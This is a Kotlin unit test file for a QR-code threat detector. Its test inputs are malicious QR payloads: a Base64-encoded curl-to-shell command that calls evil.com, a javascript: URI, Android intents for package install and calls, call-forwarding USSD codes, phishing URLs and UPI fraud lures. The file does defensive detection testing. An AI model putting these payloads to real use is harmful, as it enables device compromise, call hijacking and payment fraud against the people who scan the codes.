package com.cybernexus.ai.data.qr

import com.cybernexus.ai.data.qr.analyzer.QrPayloadParser
import com.cybernexus.ai.data.qr.analyzer.QrThreatPatternMatcher
import com.cybernexus.ai.domain.link.model.LinkAnalysisResult
import com.cybernexus.ai.domain.link.model.LinkRiskAssessment
import com.cybernexus.ai.domain.link.model.LinkRiskLevel
import com.cybernexus.ai.domain.link.model.NormalizedUrl
import com.cybernexus.ai.domain.qr.model.QrFindingSeverity
import com.cybernexus.ai.domain.qr.model.QrThreatCategory
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test

class QrThreatPatternMatcherTest {

    private lateinit var parser: QrPayloadParser
    private lateinit var matcher: QrThreatPatternMatcher

    @Before
    fun setUp() {
        parser = QrPayloadParser()
        matcher = QrThreatPatternMatcher()
    }

    @Test
    fun `detects embedded JavaScript URI execution scheme`() {
        val parsed = parser.parse("javascript:alert(1)")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.MALFORMED_WEAPONIZED))
        val criticalFinding = result.findings.find { it.category == QrThreatCategory.MALFORMED_WEAPONIZED }
        assertEquals(QrFindingSeverity.CRITICAL, criticalFinding?.severity)
    }

    @Test
    fun `detects null byte injection in payload`() {
        val parsed = parser.parse("https://safe.com\u0000payload")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.MALFORMED_WEAPONIZED))
        assertEquals(QrFindingSeverity.CRITICAL, result.findings.first().severity)
    }

    @Test
    fun `detects URL shortener as suspicious redirect`() {
        val parsed = parser.parse("https://tinyurl.com/xyz123")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.SUSPICIOUS_REDIRECT))
    }

    @Test
    fun `detects numeric raw IP address in URL`() {
        val parsed = parser.parse("http://192.168.1.100/login")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.QUISHING))
        assertTrue(result.findings.any { it.title.contains("Raw IP Host") })
    }

    @Test
    fun `detects punycode homoglyph impersonation`() {
        val parsed = parser.parse("https://xn--pypal-4ve.com/account")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.QUISHING))
        assertTrue(result.findings.any { it.title.contains("Punycode Homoglyph") })
    }

    @Test
    fun `detects credential harvesting keywords in URL`() {
        val parsed = parser.parse("https://bank-security-update.com/verify-account")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.QUISHING))
        assertTrue(result.findings.any { it.title.contains("Credential Harvesting") })
    }

    @Test
    fun `evaluates recursive Link Intelligence critical findings`() {
        val parsed = parser.parse("https://malicious-portal.org")
        val fakeLinkResult = LinkAnalysisResult(
            id = "test-link-1",
            targetUrl = "https://malicious-portal.org",
            normalizedUrl = NormalizedUrl(
                rawInput = "https://malicious-portal.org",
                scheme = "https",
                host = "malicious-portal.org",
                port = 443,
                path = "/",
                query = null,
                fragment = null,
                isIpAddress = false,
                isIpv6 = false,
                isPrivateOrLoopback = false,
                isUnusualPort = false,
                hasUserInfo = false,
                userInfoText = null,
                hasPunycode = false,
                punycodeDecodedHost = null,
                subdomainCount = 0,
                fullUrl = "https://malicious-portal.org"
            ),
            structureFindings = emptyList(),
            redirectAnalysis = null,
            domainIntelligence = null,
            riskAssessment = LinkRiskAssessment(
                score = 95,
                level = LinkRiskLevel.CRITICAL,
                summary = "Critical credential harvester detected",
                recommendedAction = "Do not open",
                findings = emptyList(),
                positiveIndicators = emptyList(),
                unverifiedChecks = emptyList()
            ),
            aiAssessment = null,
            analyzedAtMs = System.currentTimeMillis()
        )

        val result = matcher.evaluateThreats(parsed, listOf(fakeLinkResult))

        assertTrue(result.detectedCategories.contains(QrThreatCategory.QUISHING))
        assertTrue(result.findings.any { it.severity == QrFindingSeverity.CRITICAL })
    }

    @Test
    fun `detects privileged Android Intent targeting package manager`() {
        val parsed = parser.parse("intent:#Intent;action=android.intent.action.INSTALL_PACKAGE;package=com.android.packageinstaller;end")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.MALICIOUS_INTENT))
        val intentFinding = result.findings.firstOrNull { it.category == QrThreatCategory.MALICIOUS_INTENT }
        assertEquals(QrFindingSeverity.CRITICAL, intentFinding?.severity)
    }

    @Test
    fun `detects direct APK download as unauthorized sideloading`() {
        val parsed = parser.parse("https://download-repo.xyz/app-update.apk")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.UNAUTHORIZED_SIDELOADING))
        assertTrue(result.findings.any { it.severity == QrFindingSeverity.CRITICAL })
    }

    @Test
    fun `detects telephony call forwarding exploit star 21 star`() {
        val parsed = parser.parse("tel:*21*9876543210#")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.PREMIUM_CALL_EXPLOIT))
        val finding = result.findings.firstOrNull { it.category == QrThreatCategory.PREMIUM_CALL_EXPLOIT }
        assertEquals(QrFindingSeverity.CRITICAL, finding?.severity)
    }

    @Test
    fun `detects USSD service code injection`() {
        val parsed = parser.parse("tel:*#06#")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.PREMIUM_CALL_EXPLOIT))
        val finding = result.findings.firstOrNull { it.category == QrThreatCategory.PREMIUM_CALL_EXPLOIT }
        assertEquals(QrFindingSeverity.HIGH, finding?.severity)
    }

    @Test
    fun `detects SMS premium rate shortcode`() {
        val parsed = parser.parse("sms:190088?body=JOIN")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.SMS_SCAM_TRIGGER))
    }

    @Test
    fun `detects SMS OTP exfiltration lure`() {
        val parsed = parser.parse("sms:9876543210?body=Send%20your%20bank%20OTP%20code")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.SMS_SCAM_TRIGGER))
        assertTrue(result.findings.any { it.title.contains("Exfiltration") })
    }

    @Test
    fun `detects rogue unencrypted Wi-Fi network`() {
        val parsed = parser.parse("WIFI:S:PublicCafe;T:nopass;;")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.ROGUE_WIFI_CONFIG))
        assertTrue(result.findings.any { it.severity == QrFindingSeverity.HIGH })
    }

    @Test
    fun `detects honeypot SSID signature`() {
        val parsed = parser.parse("WIFI:S:airport_free_wifi;T:WPA;P:password;;")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.ROGUE_WIFI_CONFIG))
        assertTrue(result.findings.any { it.title.contains("Honeypot") })
    }

    @Test
    fun `detects reverse UPI payment fraud lure`() {
        val parsed = parser.parse("upi://pay?pa=scam@okaxis&pn=Refund&am=3000.00&tn=Claim%20your%20cashback%20refund")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.PAYMENT_HIJACK))
        val finding = result.findings.firstOrNull { it.title.contains("Reverse UPI Payment") }
        assertEquals(QrFindingSeverity.CRITICAL, finding?.severity)
    }

    @Test
    fun `detects malformed UPI missing VPA`() {
        val parsed = parser.parse("upi://pay?pn=InvalidStore&am=50.00")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.PAYMENT_HIJACK))
        assertTrue(result.findings.any { it.title.contains("Malformed") })
    }

    @Test
    fun `detects cryptocurrency transfer address`() {
        val parsed = parser.parse("bitcoin:1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.CRYPTO_THEFT))
    }

    @Test
    fun `detects weaponized contact card with phishing link`() {
        val parsed = parser.parse("""
            BEGIN:VCARD
            VERSION:3.0
            FN:Support
            URL:https://phish-bank.com
            END:VCARD
        """.trimIndent())

        val fakePhishLink = LinkAnalysisResult(
            id = "phish-1",
            targetUrl = "https://phish-bank.com",
            normalizedUrl = NormalizedUrl(
                rawInput = "https://phish-bank.com",
                scheme = "https",
                host = "phish-bank.com",
                port = 443,
                path = "/",
                query = null,
                fragment = null,
                isIpAddress = false,
                isIpv6 = false,
                isPrivateOrLoopback = false,
                isUnusualPort = false,
                hasUserInfo = false,
                userInfoText = null,
                hasPunycode = false,
                punycodeDecodedHost = null,
                subdomainCount = 0,
                fullUrl = "https://phish-bank.com"
            ),
            structureFindings = emptyList(),
            redirectAnalysis = null,
            domainIntelligence = null,
            riskAssessment = LinkRiskAssessment(
                score = 88,
                level = LinkRiskLevel.CRITICAL,
                summary = "Confirmed phishing domain",
                recommendedAction = "Block",
                findings = emptyList(),
                positiveIndicators = emptyList(),
                unverifiedChecks = emptyList()
            ),
            aiAssessment = null,
            analyzedAtMs = System.currentTimeMillis()
        )

        val result = matcher.evaluateThreats(parsed, listOf(fakePhishLink))

        assertTrue(result.detectedCategories.contains(QrThreatCategory.CONTACT_EXPLOITATION))
        assertTrue(result.findings.any { it.severity == QrFindingSeverity.CRITICAL })
    }

    @Test
    fun `detects weaponized obfuscated Base64 script payload`() {
        // Base64 of "curl -s http://evil.com/malware.sh | sh"
        val payload = "Y3VybCAtcyBodHRwOi8vZXZpbC5jb20vbWFsd2FyZS5zaCB8IHNo"
        val parsed = parser.parse(payload)
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.OBFUSCATED_PAYLOAD))
        assertTrue(result.findings.any { it.severity == QrFindingSeverity.CRITICAL })
    }

    @Test
    fun `benign plain text produces zero threat categories and positive indicator`() {
        val parsed = parser.parse("Meeting agenda: discuss architecture and review PRs.")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.isEmpty())
        assertTrue(result.findings.isEmpty())
        assertTrue(result.positiveIndicators.isNotEmpty())
    }

    @Test
    fun `benign standard Wi-Fi produces positive indicator`() {
        val parsed = parser.parse("WIFI:S:MySecureHome;T:WPA2;P:StrongKey9876;;")
        val result = matcher.evaluateThreats(parsed)

        assertFalse(result.detectedCategories.contains(QrThreatCategory.ROGUE_WIFI_CONFIG))
        assertTrue(result.positiveIndicators.any { it.contains("WPA") })
    }

    @Test
    fun `detects percent-encoded USSD call forwarding exploit`() {
        val parsed = parser.parse("tel:%2A21%2A9876543210%23")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.PREMIUM_CALL_EXPLOIT))
        val finding = result.findings.firstOrNull { it.category == QrThreatCategory.PREMIUM_CALL_EXPLOIT }
        assertEquals(QrFindingSeverity.CRITICAL, finding?.severity)
    }

    @Test
    fun `detects URL authority impersonation with at token`() {
        val parsed = parser.parse("https://paypal.com@evil-phishing.com/login")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.QUISHING))
        assertTrue(result.findings.any { it.title.contains("Authority Impersonation") })
    }

    @Test
    fun `detects reverse UPI fraud with enter pin lure`() {
        val parsed = parser.parse("upi://pay?pa=scam@bank&pn=Prize&am=1000.00&tn=Enter%20UPI%20PIN%20to%20receive%20bonus")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.PAYMENT_HIJACK))
        val finding = result.findings.firstOrNull { it.title.contains("Reverse UPI Payment") }
        assertEquals(QrFindingSeverity.CRITICAL, finding?.severity)
    }

    @Test
    fun `detects Wi-Fi payload with missing SSID as rogue config`() {
        val parsed = parser.parse("WIFI:T:WPA;P:secret123;;")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.ROGUE_WIFI_CONFIG))
        assertTrue(result.findings.any { it.title.contains("Missing Wi-Fi Network Name") })
    }

    @Test
    fun `detects direct APK download with query parameters or fragments`() {
        val parsed = parser.parse("https://downloads.evil.org/payload.apk#installer")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.UNAUTHORIZED_SIDELOADING))
        assertTrue(result.findings.any { it.severity == QrFindingSeverity.CRITICAL })
    }

    @Test
    fun `detects privileged intent action CALL`() {
        val parsed = parser.parse("intent:#Intent;action=android.intent.action.CALL;data=tel:*21*123;end")
        val result = matcher.evaluateThreats(parsed)

        assertTrue(result.detectedCategories.contains(QrThreatCategory.MALICIOUS_INTENT))
        val finding = result.findings.firstOrNull { it.category == QrThreatCategory.MALICIOUS_INTENT }
        assertEquals(QrFindingSeverity.CRITICAL, finding?.severity)
    }
}
